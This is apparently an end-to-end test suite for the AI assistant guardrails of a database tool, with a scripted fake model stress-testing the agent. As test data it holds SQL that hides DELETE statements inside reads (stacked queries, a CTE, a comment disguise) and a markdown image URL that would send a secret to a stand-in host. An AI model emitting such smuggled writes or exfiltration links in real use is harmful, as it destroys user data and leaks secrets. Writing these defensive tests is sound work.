import { expect, test, type Page } from "@playwright/test";
import { getDbConfig } from "../../fixtures/dbConfigs";
import { uniqueTestSuffix } from "../../fixtures/uniqueSuffix";
import { clearActiveAiProfile } from "../../helpers/aiSetup";
import {
  applyChangeset,
  previewWrite,
  previewWrites,
  reviewChangeset,
} from "../../helpers/changeset";
import { FakeLlm, pointProviderAtFakeLlm } from "../../helpers/fakeLlm";
import {
  ensureSqliteDbFile,
  removeSqliteDbFile,
} from "../../helpers/objectFormSqliteLifecycle";
import { withConnectionCleanup } from "../../helpers/safeCleanup";
import { ConnectionPage, SettingsPage } from "../../pages";

type StoredMessage = { id: number; role: string; content: string };
type ChatDetail = { messages: StoredMessage[]; hasMore: boolean };
type Event = { type: string; content?: string };

/** What the assistant must not do, and what a turn must not lose. A scripted model runs the real agent loop. */
test.describe("AI guardrails", () => {
  const table = "guard_items";
  let llm: FakeLlm;
  let llmUrl: string;

  test.beforeEach(async () => {
    llm = new FakeLlm();
    llmUrl = await llm.start();
  });

  test.afterEach(async () => {
    await llm.stop();
  });

  async function withItems(
    page: Page,
    suffix: string,
    run: (connectionId: number) => Promise<void>,
  ): Promise<void> {
    const connectionName = `ai-guard-${suffix}`;
    const dbPath = `/tmp/dbo-e2e-ai-guard-${suffix}.db`;
    ensureSqliteDbFile(dbPath);

    try {
      await withConnectionCleanup(page, connectionName, async () => {
        const connectionPage = new ConnectionPage(page);
        await clearActiveAiProfile(page);
        await connectionPage.goto();
        await connectionPage.waitForReady();
        await connectionPage.setupConnection(
          getDbConfig("sqlite", connectionName, dbPath),
        );
        await pointProviderAtFakeLlm(page, llmUrl);
        const connections = (await (
          await page.request.get("/api/connections")
        ).json()) as { data: Array<{ id: number; name: string }> };
        const connectionId = connections.data.find(
          (item) => item.name === connectionName,
        )?.id as number;
        await query(
          page,
          connectionId,
          `CREATE TABLE ${table} (id INTEGER PRIMARY KEY, name TEXT)`,
        );
        await query(
          page,
          connectionId,
          `INSERT INTO ${table} VALUES (1, 'a'), (2, 'b')`,
        );
        await run(connectionId);
      });
    } finally {
      removeSqliteDbFile(dbPath);
    }
  }

  async function query(
    page: Page,
    connectionId: number,
    sql: string,
  ): Promise<Array<Record<string, unknown>>> {
    const response = await page.request.post("/api/query/raw", {
      data: { connectionId, query: sql },
    });
    expect(response.status(), sql).toBe(200);
    return (
      (await response.json()) as {
        data: { data: Array<Record<string, unknown>> };
      }
    ).data.data;
  }

  const names = async (page: Page, connectionId: number): Promise<unknown[]> =>
    (
      await query(page, connectionId, `SELECT name FROM ${table} ORDER BY id`)
    ).map((row) => row.name);

  async function newChat(
    page: Page,
    connectionId: number,
    title: string,
  ): Promise<number> {
    const created = await page.request.post("/api/ai/chats", {
      data: { connectionId, title },
    });
    return ((await created.json()) as { data: { id: number } }).data.id;
  }

  async function ask(
    page: Page,
    data: Record<string, unknown>,
  ): Promise<Event[]> {
    const sent = await page.request.post("/api/ai/chat/stream", {
      data: { mode: "ask", ...data },
    });
    expect(sent.status()).toBe(200);
    return (await sent.text())
      .split("\n")
      .filter(Boolean)
      .map((line) => JSON.parse(line) as Event);
  }

  async function detail(
    page: Page,
    chatId: number,
    params: Record<string, number>,
  ): Promise<ChatDetail> {
    const response = await page.request.get(`/api/ai/chats/${chatId}`, {
      params,
    });
    expect(response.status()).toBe(200);
    return ((await response.json()) as { data: ChatDetail }).data;
  }

  const answer = (text: string): FakeLlm["reply"] => ({ text, wordDelayMs: 0 });

  test("a write hidden in a read is refused in Ask mode", async ({
    page,
  }, testInfo) => {
    await withItems(page, uniqueTestSuffix(testInfo), async (connectionId) => {
      for (const sql of [
        `WITH x AS (SELECT 1) DELETE FROM ${table}`,
        `SELECT 1; DELETE FROM ${table}`,
        `/* read */ DELETE FROM ${table} RETURNING id`,
        "PRAGMA user_version = 7",
      ]) {
        llm.script = { name: "execute_sql", args: { sql } };
        const events = await ask(page, { connectionId, message: "look" });
        expect(
          events.some((event) => event.type === "tool_error"),
          sql,
        ).toBe(true);
      }
      expect(await names(page, connectionId)).toEqual(["a", "b"]);
    });
  });

  test("apply runs once, and only for the ops the user reviewed", async ({
    page,
  }, testInfo) => {
    await withItems(page, uniqueTestSuffix(testInfo), async (connectionId) => {
      await test.step("A proposal that changed after the review is refused", async () => {
        const proposal = await previewWrites(page, llm, connectionId, [
          `UPDATE ${table} SET name = 'x' WHERE id = 1`,
          `UPDATE ${table} SET name = 'y' WHERE id = 2`,
        ]);
        const rejected = await reviewChangeset(
          page,
          proposal,
          "rejected",
          proposal.changeset.ops[0].position,
        );
        expect(rejected.status()).toBe(200);

        expect((await applyChangeset(page, proposal)).status()).toBe(409);
        expect(await names(page, connectionId)).toEqual(["a", "b"]);

        const preview = await page.request.post(
          `/api/ai/chats/${proposal.chatId}/changesets/${proposal.changeset.id}/preview`,
        );
        const { queries, version } = (
          (await preview.json()) as {
            data: { queries: string[]; version: string };
          }
        ).data;
        expect(queries).toHaveLength(1);
        proposal.changeset.version = version;
        expect((await applyChangeset(page, proposal)).status()).toBe(200);
        expect(await names(page, connectionId)).toEqual(["a", "y"]);
      });

      await test.step("Two applies at once insert the row once", async () => {
        const proposal = await previewWrite(
          page,
          llm,
          connectionId,
          `INSERT INTO ${table} (name) VALUES ('once')`,
        );
        const statuses = (
          await Promise.all([
            applyChangeset(page, proposal),
            applyChangeset(page, proposal),
          ])
        ).map((response) => response.status());
        expect(statuses.filter((status) => status === 200)).toHaveLength(1);
        expect(await names(page, connectionId)).toEqual(["a", "y", "once"]);
      });

      await test.step("An apply without a version is refused", async () => {
        const proposal = await previewWrite(
          page,
          llm,
          connectionId,
          `DELETE FROM ${table} WHERE id = 1`,
        );
        const response = await page.request.post(
          `/api/ai/chats/${proposal.chatId}/changesets/${proposal.changeset.id}/apply`,
          { data: { confirmed: true } },
        );
        expect(response.status()).toBeGreaterThanOrEqual(400);
        expect(await names(page, connectionId)).toEqual(["a", "y", "once"]);
      });
    });
  });

  test("a turn is stored as written, and regenerate asks the question once", async ({
    page,
  }, testInfo) => {
    await withItems(page, uniqueTestSuffix(testInfo), async (connectionId) => {
      const chatId = await newChat(page, connectionId, "regenerate");
      const code = "SELECT '\\d+\\n' AS re";
      const contents = async (): Promise<string[]> =>
        (await detail(page, chatId, { page: 1, count: 50 })).messages.map(
          (message) => message.content,
        );

      await test.step("Backslashes in the answer survive", async () => {
        llm.reply = answer(`First answer\n\`\`\`sql\n${code}\n\`\`\`\n`);
        await ask(page, { connectionId, chatId, message: "the question" });
        expect((await contents()).join("\n")).toContain("\\d+\\n");
      });

      await test.step("Regenerate does not repeat the question or show the first answer to the model", async () => {
        llm.reply = answer("Second answer");
        await ask(page, {
          connectionId,
          chatId,
          message: "the question",
          regenerate: true,
        });
        const asked = JSON.stringify(llm.conversations.at(-1));
        expect(asked.split("the question")).toHaveLength(2);
        expect(asked).not.toContain("First answer");

        const stored = await contents();
        expect(stored.filter((text) => text === "the question")).toHaveLength(
          1,
        );
        expect(stored.at(-1)).toContain("Second answer");
      });

      await test.step("A provider answer without choices is an error, not a crash", async () => {
        llm.noChoices = true;
        const response = await page.request.post("/api/ai/chat", {
          data: { connectionId, chatId, message: "again", mode: "ask" },
        });
        expect(response.ok()).toBe(false);
        expect(await response.text()).not.toMatch(/index out of range|panic/i);
      });
    });
  });

  test("the panel loads older messages, keeps text on Stop and hides images", async ({
    page,
  }, testInfo) => {
    test.setTimeout(90_000);
    await withItems(page, uniqueTestSuffix(testInfo), async (connectionId) => {
      const chatId = await newChat(page, connectionId, "long chat");
      for (let i = 1; i <= 7; i++) {
        llm.reply = answer(`Reply number ${i}`);
        await ask(page, { connectionId, chatId, message: `Prompt ${i}.` });
      }

      await test.step("Paging by message id has no gap or overlap", async () => {
        const newest = await detail(page, chatId, { page: 1, count: 10 });
        expect(newest.hasMore).toBe(true);
        const older = await detail(page, chatId, {
          beforeId: newest.messages[0].id,
          count: 10,
        });
        expect(older.hasMore).toBe(false);
        const ids = [...older.messages, ...newest.messages].map(
          (message) => message.id,
        );
        expect(ids).toHaveLength(14);
        expect(ids).toEqual([...new Set(ids)].sort((a, b) => a - b));
      });

      await page.reload();
      await new SettingsPage(page).openRightSidebar();
      const messages = page.getByTestId("ai-messages");
      const composer = page.getByTestId("ai-chat-input");
      await page.getByRole("button", { name: "Chat history" }).click();
      await page.getByTestId("ai-history-item").click();
      // The history menu closes on a click outside it.
      await composer.click();
      await expect(page.getByTestId("ai-history-item")).toHaveCount(0);

      await test.step("Load more brings the first messages, then goes away", async () => {
        await expect(messages).toContainText("Reply number 7", {
          timeout: 15000,
        });
        await expect(messages).not.toContainText("Prompt 1.");
        const loadMore = messages.getByRole("button", { name: /load more/i });
        await loadMore.click();
        await expect(messages).toContainText("Prompt 1.");
        await expect(loadMore).toHaveCount(0);
      });

      await test.step("Stop keeps the text that already arrived", async () => {
        llm.reply = {
          text: `Partial answer begins ${"word ".repeat(400)}`,
          wordDelayMs: 100,
        };
        await composer.fill("tell me a lot");
        await composer.press("Enter");
        await expect(messages).toContainText("Partial answer begins", {
          timeout: 15000,
        });
        await page.getByTestId("ai-chat-cancel").click();
        await expect(page.getByTestId("ai-chat-cancel")).toHaveCount(0);
        await expect(messages).toContainText("Partial answer begins");

        await expect
          .poll(async () =>
            (await detail(page, chatId, { page: 1, count: 3 })).messages
              .map((message) => message.content)
              .join("\n"),
          )
          .toContain("Partial answer begins");
      });

      await test.step("An image in the answer is never requested", async () => {
        let requested = false;
        await page.route("**/leak.test/**", async (route) => {
          requested = true;
          await route.abort();
        });
        llm.reply = answer(
          "Look: ![x](https://leak.test/p.png?d=secret) image done",
        );
        await composer.fill("show an image");
        await composer.press("Enter");
        await expect(messages).toContainText("image done", { timeout: 15000 });
        await expect(messages.locator("img")).toHaveCount(0);
        expect(requested).toBe(false);
      });
    });
  });
});
